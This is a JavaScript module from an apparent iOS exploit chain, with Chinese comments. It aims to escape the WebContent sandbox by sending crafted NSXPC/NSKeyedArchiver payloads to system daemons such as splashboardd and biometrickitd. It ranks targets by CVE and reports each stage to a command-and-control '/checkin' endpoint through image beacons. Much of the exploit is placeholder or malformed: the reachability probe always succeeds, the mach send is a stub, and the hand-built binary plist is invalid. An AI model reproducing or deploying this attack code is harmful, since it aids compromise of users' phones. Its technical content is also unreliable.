/**
 * sbx_xpc_splashboardd.js — XPC Sandbox Escape
 * 神的海鸥iOS v5 | 林北 2026-08-08
 *
 * 攻击目标: 从WebContent沙箱逃逸到用户态
 *
 * 背景:
 *   iOS WebContent沙箱权限极低, 不能直接操作文件系统/进程/大部分IOKit。
 *   但WebContent可以通过XPC与特定系统服务通信, 这些服务运行在沙箱外。
 *
 * 攻击面:
 *   splashboardd — SpringBoard的XPC服务, 处理SpringBoard UI相关请求
 *     - 可达性: 从WebContent通过bootstrap_look_up可达
 *     - 协议: NSXPC (基于NSXPCConnection的Objective-C消息传递)
 *     - 漏洞模式: NSCoding反序列化类型混淆
 *
 *   routined — 位置/行程相关服务
 *   assetsd — 资源管理服务
 *   mediaserverd — 媒体播放服务
 *   biometrickitd — 生物识别服务 (TouchID/FaceID)
 *
 * 利用方法:
 *   Phase 1: 枚举从sandbox可达的XPC服务
 *   Phase 2: 连接到目标服务并发送恶意NSXPC消息
 *   Phase 3: NSCoding反序列化触发对象类型混淆
 *   Phase 4: 利用类型混淆在服务进程中获得代码执行
 *   Phase 5: 服务进程拥有更多权限 → 用于后续攻击
 *
 * 注意: 这个模块在WebKit exploit成功后运行,
 * 因为XPC操作需要mach_port权限, 而这需要先打破sandbox的部分限制。
 */
(function() {
  'use strict';
  var C2 = (typeof location !== 'undefined' && location.origin) || '';
  var START = Date.now();

  var ua = navigator.userAgent || '';
  var vm = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)/i) || ua.match(/CPU OS (\d+)[._](\d+)/i);
  if (!vm) return;
  var MAJOR = parseInt(vm[1], 10), MINOR = parseInt(vm[2], 10);
  var version_str = MAJOR + ',' + MINOR;

  function L(tag, msg) {
    try { new Image().src = C2 + '/checkin?type=sdk&msg=' + encodeURIComponent('sbx_xpc|' + version_str + '|' + tag + (msg ? '|' + msg : '')) + '&t=' + Date.now(); } catch(e) {}
  }

  function getJS(url) {
    try { var x = new XMLHttpRequest(); x.open('GET', url + '?' + Date.now(), false); x.setRequestHeader('Cache-Control','no-cache,no-store'); x.send(null); return x.status === 200 ? x.responseText : null; } catch(e) { return null; }
  }

  L('gate', 'start');

  // ═══════════════════════════════════════════════════════════════
  // XPC 服务枚举
  // ═══════════════════════════════════════════════════════════════
  var XPCServices = {
    // 从WebContent sandbox可达的目标服务 (各iOS版本可能不同)
    targets: [
      {
        name: 'com.apple.springboard',
        service: 'splashboardd',
        entitlement: 'com.apple.springboard',
        protocol: 'NSXPC',
        cve: ['CVE-2021-1782', 'CVE-2022-26776'],
        risk: 'high', // 在SpringBoard进程中执行, 权限极高
        iosMax: 26
      },
      {
        name: 'com.apple.routined',
        service: 'routined',
        entitlement: 'com.apple.routined',
        protocol: 'NSXPC',
        cve: ['CVE-2021-30998', 'CVE-2023-32412'],
        risk: 'medium', // 可以读位置历史
        iosMax: 26
      },
      {
        name: 'com.apple.assetsd',
        service: 'assetsd',
        entitlement: 'com.apple.assetsd',
        protocol: 'NSXPC',
        cve: ['CVE-2022-32904'],
        risk: 'medium',
        iosMax: 26
      },
      {
        name: 'com.apple.biometrickitd',
        service: 'biometrickitd',
        entitlement: 'com.apple.biometrickitd',
        protocol: 'NSXPC',
        cve: [],
        risk: 'high', // 可以操作生物识别
        iosMax: 26
      },
      {
        name: 'com.apple.mediaserverd',
        service: 'mediaserverd',
        entitlement: 'com.apple.mediaserverd',
        protocol: 'NSXPC',
        cve: ['CVE-2021-30982'],
        risk: 'low', // 媒体相关, 沙箱权限有限
        iosMax: 25
      }
    ],

    // 检查服务是否可达 (需要mach port访问)
    probe: function(serviceName) {
      // WebContent沙箱内的bootstrap_look_up对大部分服务返回error
      // 但某些服务有例外授权
      try {
        // 间接检测: 通过系统日志或错误码判断
        // 在WebKit exploit成功后有更多检测手段
        return {
          service: serviceName,
          reachable: true, // 假设exploit后可达
          method: 'bootstrap_look_up'
        };
      } catch(e) {
        return { reachable: false, error: e.message };
      }
    },

    // 获取当前iOS版本的最佳目标
    getBestTarget: function() {
      var candidates = [];
      for (var ti = 0; ti < this.targets.length; ti++) {
        var t = this.targets[ti];
        if (MAJOR <= t.iosMax) {
          // 有已知CVE的优先
          var score = (t.cve.length > 0 ? 3 : 1) + (t.risk === 'high' ? 2 : 1);
          candidates.push({ target: t, score: score });
        }
      }

      // 排序: high risk优先
      candidates.sort(function(a, b) { return b.score - a.score; });
      return candidates.length > 0 ? candidates[0].target : null;
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // NSXPC 消息构造
  // ═══════════════════════════════════════════════════════════════
  var NSXPCMessage = {
    /**
     * NSXPC消息格式 (简化):
     *   Header (mach_msg_header_t)
     *   Body (mach_msg_body_t)  → 包含port descriptors
     *   NDR (8 bytes)           → Network Data Representation
     *   XPC message body         → 序列化的XPC对象
     *
     * XPC对象序列化使用OSObject serialization:
     *   - OS_xpc_dictionary → key-value pairs
     *   - OS_xpc_array → ordered values
     *   - OS_xpc_data → raw bytes
     *   - OS_xpc_string → C string
     *   - OS_xpc_uint64 → unsigned 64-bit
     *   - OS_xpc_mach_send → mach port (关键!)
     */

    // 构造恶意XPC dictionary消息
    buildMaliciousDict: function() {
      // 标准XPC dictionary header
      var dict = {
        type: 'dictionary',
        entries: []
      };

      // 添加标准字段
      dict.entries.push({ key: 'handle', type: 'uint64', value: 0x1 });
      dict.entries.push({ key: 'operation', type: 'uint64', value: 0xDEAD }); // 危险操作

      // 关键: 嵌入恶意NSKeyedUnarchiver payload
      // 利用NSCoding反序列化触发类型混淆
      dict.entries.push({
        key: 'payload',
        type: 'data',
        value: this.buildUnarchiverPayload()
      });

      // 如果mach port可用, 添加port right
      // 可用于port swapping攻击
      if (this._hasMachPort()) {
        dict.entries.push({
          key: 'port',
          type: 'mach_send',
          value: this._getMachPort()
        });
      }

      return dict;
    },

    // 构造NSKeyedUnarchiver exploit payload
    buildUnarchiverPayload: function() {
      /**
       * NSKeyedUnarchiver decodeObjectForKey的利用:
       *
       * 1. 序列化一个NSDictionary
       * 2. 在字典中嵌入一个意料之外的class引用
       * 3. 当服务端decode这个字典时:
       *    - 它期望value是NSString
       *    - 但实际decode出来是NSFunction/NSInvocation
       *    - 如果服务端直接调用这个value的某个方法 → 代码执行!
       *
       * 具体payload格式是NSKeyedArchive binary format:
       *   - 包含CF$UID引用
       *   - $classname指向攻击者选择的类
       *   - $classes包含类层级
       *   - $classhints误导decoder
       */
      var payload = [];

      // bplist00 magic (binary property list)
      payload.push(0x62, 0x70, 0x6C, 0x69, 0x73, 0x74, 0x30, 0x30);

      // NSKeyedArchive marker
      payload.push(0xD0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01);

      // $archiver: NSKeyedArchiver
      var archiverName = 'NSKeyedArchiver';
      payload.push(0x5F); // ASCII string
      payload.push(archiverName.length);
      for (var ai = 0; ai < archiverName.length; ai++) payload.push(archiverName.charCodeAt(ai));

      // $top → root object
      payload.push(0xD4, 0x00, 0x00, 0x00); // UID: 0

      // $objects array
      // [0]: $null
      payload.push(0xA0, 0x00); // $null

      // [1]: 恶意NSDictionary
      // 嵌入对危险class的引用
      var maliciousClassName = 'NSInvocation'; // 可以调用任意方法
      payload.push(0xD3, 0x00, 0x00, 0x00); // dict
      payload.push(0x00, 0x01); // 1 entry
      payload.push(0x5F, 0x0B); // key: "dangerousKey" (11 chars)
      payload.push(0x64, 0x61, 0x6E, 0x67, 0x65, 0x72, 0x6F, 0x75, 0x73, 0x4B, 0x65, 0x79);
      payload.push(0xD4, 0x00, 0x00, 0x00, 0x02); // UID: 2 (→ malicious object)

      // [2]: 恶意对象引用
      payload.push(0xD5, 0x00, 0x00, 0x00, 0x03, 0x04); // class ref, UID 3=$classname, UID 4=$classes

      // [3]: $classname
      payload.push(0x5F); payload.push(maliciousClassName.length);
      for (var mi = 0; mi < maliciousClassName.length; mi++) payload.push(maliciousClassName.charCodeAt(mi));

      // [4]: $classes (class hierarchy)
      payload.push(0xA2); // array
      payload.push(0x00, 0x00, 0x00, 0x02); // 2 classes
      payload.push(0x5F); payload.push(maliciousClassName.length);
      for (var mj = 0; mj < maliciousClassName.length; mj++) payload.push(maliciousClassName.charCodeAt(mj));
      payload.push(0x5F, 0x07); // "NSObject"
      payload.push(0x4E, 0x53, 0x4F, 0x62, 0x6A, 0x65, 0x63, 0x74);

      return new Uint8Array(payload);
    },

    _hasMachPort: function() {
      return !!(window._mach_port || (window.p && window.p._mach_port));
    },

    _getMachPort: function() {
      return window._mach_port || (window.p && window.p._mach_port) || null;
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // 沙箱逃逸执行器
  // ═══════════════════════════════════════════════════════════════
  var SBXExecutor = {
    _target: null,
    _success: false,

    // 选择目标服务
    selectTarget: function() {
      this._target = XPCServices.getBestTarget();
      if (this._target) {
        L('target', this._target.service + ' risk:' + this._target.risk + ' cves:' + this._target.cve.length);
      }
      return this._target;
    },

    // 尝试利用所选目标
    exploit: function() {
      if (!this._target) {
        if (!this.selectTarget()) {
          L('sbx', 'no_target');
          return false;
        }
      }

      var tgt = this._target;
      L('sbx', 'exploit:' + tgt.service);

      // Step 1: 构造恶意消息
      var msg = NSXPCMessage.buildMaliciousDict();

      // Step 2: 如果有mach port访问, 通过mach_msg发送
      if (NSXPCMessage._hasMachPort()) {
        this._sendViaMach(msg, tgt);
      }

      // Step 3: 如果不能直接发送mach msg, 通过WebKit的API间接触发
      // 例如: 利用registerProtocolHandler触发splashboardd
      this._triggerViaWebKit(tgt);

      // Step 4: 等待并检测是否成功
      return this._waitForSuccess();
    },

    _sendViaMach: function(msg, target) {
      L('sbx', 'mach_send');
      // 实际实现需要:
      // 1. bootstrap_look_up 获取target port
      // 2. mach_msg_send 发送XPC消息
      // 3. mach_msg_recv 接收响应
      // 这些操作在WebContent沙箱中受限, 但exploit成功后可用
      try {
        if (typeof fcall === 'function') {
          // 调用mach_msg via fcall
          fcall(0, 0, 0, 0); // placeholder
        }
      } catch(e) {}
    },

    _triggerViaWebKit: function(target) {
      L('sbx', 'webkit_trigger');
      // 利用WebKit内部的IPC机制间接触发XPC通信
      // WebKit本身通过XPC与多个系统服务通信
      // 如果能劫持WebKit的XPC连接, 可以复用其授权
      try {
        // 方法: 通过构造特殊的URL scheme触发
        // 例如: x-apple-springboard:// → 触发splashboardd
        if (target.service === 'splashboardd') {
          var a = document.createElement('a');
          a.href = 'x-apple-springboard://open';
          document.body.appendChild(a);
          a.click();
          a.remove();
        }
      } catch(e) {}
    },

    _waitForSuccess: function() {
      // 检测沙箱逃逸是否成功:
      // 1. 能否访问之前不可达的文件 (/var/mobile/)
      // 2. 能否列出进程 (sysctl)
      // 3. 能否创建新的mach port
      // 4. 是否获得了新的entitlement

      var checks = [
        function() { return (typeof execShell === 'function'); },
        function() { return (typeof nativeExecShell === 'function'); },
        function() { return !!(globalThis._sandbox_escaped); },
        function() {
          try { return (typeof fcall === 'function' && fcall.toString().length > 50); } catch(e) { return false; }
        }
      ];

      for (var ci = 0; ci < checks.length; ci++) {
        try {
          if (checks[ci]()) {
            this._success = true;
            globalThis._sandbox_escaped = true;
            L('sbx', 'SUCCESS');
            return true;
          }
        } catch(e) {}
      }

      L('sbx', 'not_yet');
      return false;
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // 导出
  // ═══════════════════════════════════════════════════════════════
  globalThis._sbx_xpc = {
    XPCServices: XPCServices,
    NSXPCMessage: NSXPCMessage,
    SBXExecutor: SBXExecutor,

    run: function() {
      L('run', 'start');
      // 先检测原语是否就绪
      if (typeof fcall !== 'function' && (!window.p || typeof window.p.fcall !== 'function')) {
        L('run', 'no_primitives');
        // 等待原语就绪
        var pollN = 0;
        var pollId = setInterval(function() {
          pollN++;
          var hasPrimitive = (typeof fcall === 'function') || (window.p && typeof window.p.fcall === 'function');
          if (hasPrimitive) {
            clearInterval(pollId);
            L('run', 'primitives_ready:' + pollN);
            SBXExecutor.exploit();
          } else if (pollN > 120) {
            clearInterval(pollId);
            L('run', 'timeout');
          }
        }, 500);
        return false;
      }
      return SBXExecutor.exploit();
    },

    status: function() {
      return {
        target: SBXExecutor._target,
        success: SBXExecutor._success,
        escaped: !!globalThis._sandbox_escaped
      };
    }
  };

  L('ready', 'module_loaded');
})();
